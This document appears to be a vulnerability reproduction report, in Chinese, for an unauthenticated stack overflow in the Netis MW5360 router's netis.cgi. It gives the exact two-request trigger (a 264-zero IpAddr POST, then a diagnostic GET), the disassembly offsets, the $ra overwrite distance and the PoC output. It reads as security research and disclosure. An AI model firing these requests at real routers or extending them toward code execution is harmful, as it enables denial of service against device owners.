# VULN-mw5360-37-stkof-gettoolsresults-line —— Netis MW5360 V1.0.1.7563 get_tools_results 结果文件长行栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它），函数 `get_tools_results`（0x40cb10）
- 类型：CWE-121 栈缓冲区溢出 —— `fgets(buf, 0x1000, f)` 把 `/tmp/result` 的一行读进 0x100 字节栈缓冲区，
  随后 `memcpy(tmp, buf, strlen(buf)-1)` 把整行再拷进 0x100 字节栈临时缓冲区；行长 L≥268 时覆盖保存的 `$ra`
- 触发（两发未认证请求，无 Cookie）：
  1. `POST /cgi-bin/skk_set.cgi` 表单 `tools_set=1`、`type=1`、`IpAddr=<264 个 '0'>1.0.0.1`（271 字符）——
     setTools 拼出 `ping -c 4 -s 56 <IpAddr> -W 1000 > /tmp/result &`，busybox ping 首行是
     `PING <原样输入的 host> (<解析出的 IP>): 56 data bytes`，于是 `/tmp/result` 首行 301 字节
  2. `GET /cgi-bin/skk_get.cgi?app=diagnostic` —— skk_get→loop_get 调 `get_tools_results`，读上面的长行 → 栈溢出 → SIGSEGV
- 可观察现象（对照 → 触发）：
  - 基线（`/tmp/result` 不存在）：`skk_get.cgi?app=diagnostic` HTTP 200，完整 JSON（18880 字节），
    `"result":"The Router is ready."`，`/var/log/boa.log` 无 `segv_handler`
  - 对照（`IpAddr=127.0.0.1`，`/tmp/result` 首行 41 字节）：200，完整 JSON（19249 字节，以 `}` 收尾），
    `result` 字段是 ping 输出，无崩溃
  - 触发（`/tmp/result` 首行 301 字节）：`GET skk_get.cgi?app=diagnostic` HTTP 200 但 **body 被截断**
    （19291 字节，不闭合，停在 result 字段中间），`/var/log/boa.log` 新增
    `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`；之后每次 `skk_get.cgi` 请求都会再次 SIGSEGV；
    `boa` 进程仍在（`GET /login.html` → 200）
- 证据（本目录）：
  - `evidence/VULN-mw5360-37-stkof-gettoolsresults-line.pcap` —— 150 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-37-stkof-gettoolsresults-line.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发、稳定崩掉 skk_get 的 CGI 子进程，且每次请求都崩）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**

（说明：只计“未认证稳定崩溃/拒绝服务”的 A:H；溢出把保存的 `$ra` 覆盖为 0x30303030（'0'*4），
未进一步验证可控跳转/代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi?app=routerState` 确认 `login_flag=0`。
- 不需要非默认配置：容器出厂 MIB 即可。
- 输入限制：`IpAddr` 走 setTools 的 4 字节黑名单（空格 `0x20` / `|` / `;` / `&`），
  271 字符的 `0`+`1.0.0.1` 全是字母数字和 `.`，黑名单放行；`inet_aton` 把前导一堆 `0` 当八进制解析成 `1.0.0.1`，
  ping 因此解析成功并把原样 host 打印在首行（正是这一点让行长 = 30 + host 长度）。
- **连带效应（已在 §7 注明边界）**：同一个 `POST skk_set.cgi` 也触发 `setTools` 里 0x80 栈缓冲区的
  `sprintf` 溢出（已单独交付为 `VULN-mw5360-30`）。它发生在 `system()` 已经启动 ping **之后**，
  只杀死 skk_set 的那次 CGI 子进程（`/tmp/lock_all.lock` 残留，之后 `skk_set.cgi` 返回 `["LOCK"]`），
  `skk_get.cgi` 仍可正常进入 handler —— 本条证明的崩溃是 `boa.log` 里 `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`
  那一行，落在 `get_tools_results` 而不是 setTools。
- 溢出覆盖的 `$ra` 四字节来自文件内容的第 264–267 字节（本 PoC 是 host 里的 `'0'*4` → 0x30303030），
  内容不是任意字节，但足以 100% 稳定崩溃。
- 持久性：`/tmp/result` 不清掉之前，每次 `skk_get.cgi` 请求都会再次触发栈溢出（实测连续 3 次
  skk_get 均新增 segv 行）——未认证 DoS 可持续。
- 未验证：真实设备上是否同样，以及溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_toolres_4 netis-mw5360:1.0.1.7563`（镜像名按 `docker images` 自发现），
  `docker port mw5360_toolres_4 80/tcp` 得宿主端口 56472
- 容器内观测（lab 特有）：`docker exec <容器> /hostbin/busybox sh -c "cat /var/log/boa.log"`、
  `cat /tmp/result`；真实设备上这条日志就是串口/boa 日志里的同一行。PoC 通过
  `docker ps` 按端口反查容器名，属于 lab 辅助步，不代表真实设备需要它。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv，/tmp/result 不存在）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_toolres_4 "$IMG"
PORT=$(docker port mw5360_toolres_4 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 手动跑 PoC（可选先验证；跑完容器就处于崩溃态，再跑需换新容器）
python3 poc/vuln-mw5360-37-stkof-gettoolsresults-line.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（本次交付证据即由此生成）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-37-stkof-gettoolsresults-line.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-37-stkof-gettoolsresults-line \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest

# 4) 交付门禁自查
bash $KIT/scripts/delivery-check.sh /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-37-stkof-gettoolsresults-line.pcap`，150 帧，97776 字节
- sha256：`63dfce35de0b32064e7c594242007820ac83e8281a7fc038bec719750d368449`
- 本次运行 nonce：`RV-76dd33a42ce1d25304c329f4`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，出现 7 次，
  repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56472,http -Y http`）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?app=routerState` → frame 25: 200（未登录 `login_flag=0`）
  - frame 33: `GET /cgi-bin/skk_get.cgi?app=diagnostic`（基线，无 /tmp/result）→ frame 51: 200，18880 字节
  - frame 60: `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 35：`tools_set=1&type=1&IpAddr=127.0.0.1`）
    → frame 65: 200，body `["SUCCESS"]`
  - frame 73: `GET /cgi-bin/skk_get.cgi?app=diagnostic`（对照读取）→ frame 93: 200，19249 字节，完整 JSON
  - frame 102: `POST /cgi-bin/skk_set.cgi`（触发，Content-Length 297：`tools_set=1&type=1&IpAddr=` + 264 个 `0` + `1.0.0.1`）
    → frame 106: 200，body **为空**（setTools 退栈时的独立溢出，见 §2 连带）
  - frame 115: `GET /cgi-bin/skk_get.cgi?app=diagnostic`（本条触发）→ frame 135: 200，19291 字节，**截断**（不闭合）
  - frame 143: `GET /login.html` → frame 145: 200（5107 字节，boa 存活）
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56472

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] baseline: skk_get?app=diagnostic invokes get_tools_results (result='The Router is ready.', complete JSON): HTTP 200 len=18880
[PASS] control: tools_set=1 & type=1 & IpAddr=127.0.0.1 -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: /tmp/result holds the short ping output (line1 length <= 265): line1_len=41
[PASS] control: skk_get?app=diagnostic reads /tmp/result, returns COMPLETE JSON, no crash: HTTP 200 len=19249 ends}=True
[PASS] control: short /tmp/result adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: tools_set with 271-char numeric IpAddr kills the skk_set child (empty body; VULN-30 side effect): HTTP 200 body=''
[PASS] trigger: /tmp/result first line is > 265 bytes (memcpy length = len-1 >= 268): line1_len=301
[PASS] trigger: skk_get?app=diagnostic response is TRUNCATED (get_tools_results died mid-print): HTTP 200 len=19291 ends}=False
[PASS] trigger: boa.log records skk_get.cgi segv_handler (SIGSEGV): segv_count 0->2 tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0] | ./skk_get.cgi(segv_handler+0x40)[0x4071d0]
[PASS] boa still serving /login.html (only the CGI child dies): HTTP 200
REPRO_VERDICT: PASS ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`；
`/tmp/result` 首行 301 字节；后续再发 `skk_get.cgi` 仍继续崩（实测 3 次均新增 segv 行）；
`boa` 仍在服务（`/login.html` 200）。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- CGI 分发表（0x43a8c0，12 字节表项 `{name, fn, flags}`）：`skk_get.cgi` → 0x413720 `skk_get`；
  `skk_set.cgi` → 0x419790 `skk_set`。
- `skk_get`（0x413720）→ `loop_get`（0x413400）遍历 getter 表；app 名表（0x43b1bc，8 字节
  `{name, ptr}`）里 `diagnostic` → 0x43a9d0，该表 12 字节表项 `{name, type, fn}`：
  `{"result", 0, 0x40cb10 get_tools_results}`。`loop_get` 对 type 0 表项打印 `"<name>":` 后 `jalr fn`。
- `setTools`（0x41458c）type==1 分支（0x414780，模板 0x4278a4）：
  `sprintf(buf, "ping -c 4 -s 56 %s -W 1000 > %s &", IpAddr, "/tmp/result")` → `system(buf)` (0x414818)。
  另一分支 0x4278c8 `traceroute -I -m 20 %s > %s &` 同样把输出重定向到 /tmp/result。
- `get_tools_results`（0x40cb10）栈帧：`addiu $sp,$sp,-0x1228; sw $ra,0x1224($sp); sw $fp,0x1220($sp); move $fp,$sp`：
  - `fp+0x1c` 行缓冲 **0x100**（memset 0x40cb38）
  - `fp+0x11c` 累加缓冲 0x1000（memset 0x40cb54）
  - `fp+0x111c` 临时缓冲 **0x100**（memset 0x40cb70）
  - 打开 `/tmp/result`（0x42611c）"r"；打不开则打印 `The Router is ready.`（0x426128）并返回
  - 循环：`fgets($fp+0x1c, 0x1000, f)`（0x40cc70/0x40cc7c）→ `strlen(buf)-1`（0x40cbd0..0x40cc00）→
    `memcpy($fp+0x111c, $fp+0x1c, n)`（0x40cbfc）→ `sprintf(acc+strlen(acc), "%s;", tmp)`（0x40cc34）
  - 收尾：`fclose` → `printf("%s", acc)`（0x40ccac）→ `lw $ra,0x1224($sp); jr $ra`（0x40ccc0/0x40cccc）
- 距离：`0x1224 - 0x111c = 0x108 = 264` 字节。`n = strlen(buf)-1`（`strlen` 含行尾 `\n`，即等于该行去掉 `\n`
  的长度）。行长（不含 `\n`）≥ 268 时 `memcpy` 就会写到 `$ra`（偏移 264..267）。
  本 PoC 首行 301 字节 → `memcpy` 301 字节，`$ra` 被行内第 264..267 字节（`'0'*4` = 0x30303030）覆盖 → 返回时 SIGSEGV。
- 顺带：`fgets` 的 n=0x1000 而缓冲区只有 0x100，单行 > 0x100 还会先冲进 0x1000 累加缓冲区（同一函数的第二个越界点）。
- 触发前 boa.log 里 `----------[tools_set=1]----------` 与 `[loop_set,...]` 表明分派确实落在 tools_set 上；
  本次 run 的 segv 行里的 `skk_get.cgi` 前缀说明崩溃发生在 `skk_get` 的 CGI 进程里。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 容器刚起、无 /tmp/result | boa.log 无 segv；skk_get 完整 JSON、`result="The Router is ready."` | 18880 字节、完整、segv_count=0 |
| 未登录态 | `GET skk_get.cgi?app=routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `tools_set=1&type=1&IpAddr=127.0.0.1` | 200 `["SUCCESS"]`，/tmp/result 首行 41 字节 | 200 `["SUCCESS"]`、line1_len=41 |
| 对照读取 | `GET skk_get.cgi?app=diagnostic` | 200 完整 JSON（ends `}`），无 segv | 19249 字节、ends `}`、segv_count 仍 0 |
| 触发文件 | `tools_set=1&type=1&IpAddr=` 264×`0`+`1.0.0.1` | /tmp/result 首行 > 265 字节 | line1_len=301，ping 解析出 1.0.0.1 |
| 触发 | 随后 `GET skk_get.cgi?app=diagnostic` | body 截断（get_tools_results 中途死） | 200、19291 字节、ends `}`=False、停在 result 字段中间 |
| 触发证据 | 读 `/var/log/boa.log` | 新增 `skk_get.cgi` 的 segv_handler 行 | `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`，segv_count 0→2 |
| 服务存活 | `GET /login.html` | 200 | 200（5107 字节） |

判定：同时满足「对照完整读取不崩 + 触发稳定 SIGSEGV（skk_get 的 segv_handler 行）+ body 截断」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出把保存的 `$ra` 覆盖为 0x30303030（`'0'*4`），足以稳定崩溃；但未构造可控跳转
  （需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。“可控执行流”只到“可覆盖 `$ra` 的
  四字节”为止，未证实能执行任意代码，故 CVSS 只按 A:H 记 7.5。
- **连带 VULN-30**：本 PoC 的第一个 POST 同时命中了 `setTools` 的 0x80 缓冲区 `sprintf` 溢出（VULN-mw5360-30），
  所以 `skk_set.cgi` 那次请求 body 为空、`/tmp/lock_all.lock` 残留，后续 `skk_set.cgi` 返回 `["LOCK"]`。
  这个溢出在 `system()` **之后** 才崩，并不影响 ping 写 /tmp/result，也不影响 skk_get 的崩溃路径；
  但“同一发请求里两个 bug 相邻”这一点要在阅读时区分开：本条证据的 segv 行是 `skk_get.cgi`。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 skk_get.cgi 是否仍无需登录未验证。
- **精确阈值**：静态给出 `$ra` 偏移 264（行长 ≥ 268 起）；实测只有 41 字节（不崩）和 301 字节（崩）
  两个点，未逐字节标定临界值。
- **未测 traceroute 分支（type=2）与 rltraceroute6 分支**：两者同样写 /tmp/result；
  traceroute 首行模板 `traceroute to %s (%s), %d hops max, %d byte packets` 也带原样 host，
  静态看同样可把行长推过 268，但未单独验证。
- **未测 getAtResult（/tmp/atResult）路径**：本轮未把它做成可复现条目（见同批次排查说明）。
- **未测其它 getter 表入口**：`app=diagnostic` 只是一个方便入口；实测任何 `skk_get.cgi` 响应
  （如 `app=routerState`）都含 `result` 字段，即都走 get_tools_results，但本轮只在 `app=diagnostic` 上抓包。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-30-stkof-settools-ipaddr.md`（同一 POST 的 setTools 溢出）、
  `REPORT-VULN-mw5360-01-cmdinj-settools.md`（setTools 命令注入）、
  `REPORT-VULN-mw5360-32-stkof-atcommand-sprintf.md`（atCommand 的 sprintf 溢出）
